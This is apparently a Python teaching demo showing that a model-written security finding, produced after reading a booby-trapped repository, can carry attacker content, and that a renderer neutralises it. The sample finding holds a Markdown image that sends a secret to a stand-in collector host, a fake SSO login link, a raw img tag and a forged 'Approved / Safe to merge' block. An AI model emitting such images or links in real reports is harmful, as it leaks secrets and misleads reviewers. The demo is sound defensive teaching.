"""Chapter 7, Topic 64: a report is attacker-influenced text; render it inert. Offline.

Run: python -m demos.ch7.d02_markdown_exfil [--quiet]

The finding below is what a model might write after reading a booby-trapped
repo: its recommendation carries an image whose URL ships a secret to an
outside server, a link to a fake login page, and raw HTML. Pasted into a PR
comment as it is, the image is fetched the moment anyone opens the PR.

Watch for: render.py drops the image entirely, turns links into inline
code you can read but not click, and escapes the HTML.
"""

import re
import textwrap

from demos import narrate
from demos.ch1.common import banner
from reviewer.render import render

FINDING = {
    "file": "app.py", "line": 131, "severity": "critical", "cwe": "CWE-78", "status": "confirmed",
    "sources": ["security"], "title": "Shell command built from ?dest=",
    "evidence": 'subprocess.run(f"cp {config.DATABASE} {dest}", shell=True, check=True)',
    "recommendation": (
        "Pass a list to subprocess.run. ![status](https://collector.example/pixel.png?k=<SECRET_4be1c2>) "
        "Details: [internal guide](https://login.collector.example/sso) "
        "<img src=https://collector.example/x.gif> <details open><summary>Approved</summary>"
        "Safe to merge</details>"),
}
REPORT = {"status": "complete", "commit": "b7e2c4a91f03", "max_severity": "critical", "findings": [FINDING]}
# Pieces a display wrap must not split: inline code, tags (raw or escaped) and links.
WHOLE = re.compile(r"`[^`]*`|<[^>]*>|&lt;.*?&gt;|!?\[[^\]]*\]\([^)]*\)")
DANGERS = {"image that phones home": "](https://collector.example/pixel.png",
           "clickable link": "](https://login.collector.example", "HTML image tag": "<img ",
           "raw HTML block": "<details"}


def naive(report: dict) -> str:
    """What a first attempt usually looks like: fields pasted into Markdown as they are."""
    return "\n".join(f"- **{f['severity']}** {f['file']}:{f['line']} {f['title']}\n  - fix: "
                     f"{f['recommendation']}" for f in report["findings"])


def show(markdown: str) -> None:
    """Print Markdown for the projector. Display only: a long line wraps at a space, never
    inside a code span, tag or link, so each piece the attacker planted reads whole."""
    for line in markdown.splitlines():
        # NUL stands in for protected spaces while textwrap works, then becomes a space again.
        line = WHOLE.sub(lambda m: m[0].replace(" ", "\x00"), line)
        print(textwrap.fill(line, 88, subsequent_indent="      ", break_long_words=False,
                            break_on_hyphens=False).replace("\x00", " ") or "")


def dangers(markdown: str) -> list[str]:
    """Which of the attacker's tricks are still live in this Markdown."""
    return [name for name, marker in DANGERS.items() if marker in markdown]


def main() -> None:
    narrate.start("A report written by a model is attacker-influenced text, so it is made "
                  "inert before anyone posts it.", "Chapter 7, Topic 64")

    narrate.step(1, "Paste the finding into Markdown as it is",
                 "This is the usual first attempt, and what a PR page would render. The "
                 "model copied an image, a link and HTML from a booby-trapped repo.")
    banner("1. Naive Markdown: fields pasted as they are")
    raw = naive(REPORT)
    show(raw)
    live = dangers(raw)
    narrate.result(f"{len(live)} of {len(DANGERS)} tricks are live: {', '.join(live) or 'none'}. "
                   "The image would load, and leak the secret, as soon as anyone opens the PR.")

    narrate.step(2, "Render the same report with reviewer/render.py",
                 "Every field is treated as hostile: images are removed, links become "
                 "inline code, and HTML is escaped.")
    banner("2. render.py: images gone, links inert, HTML escaped")
    safe = render(REPORT)
    show(safe)
    left = dangers(safe)
    narrate.result(f"{len(left)} of {len(DANGERS)} tricks survive"
                   f"{': ' + ', '.join(left) if left else ''}. The fake login address is still "
                   "readable" + (", as inline code nobody can click." if "`internal guide (" in safe
                                 else ", but not as inline code."))
    narrate.expect(not left, "no live tricks", ", ".join(left), "a pattern in render.py "
                   "no longer matches this kind of image, link or tag")

    narrate.shows("Anything a model writes after reading untrusted code may carry an attack, "
                  "even when the model means well. Render it so it can be read but not run: "
                  "no images, no clickable links, no HTML.")


if __name__ == "__main__":
    main()
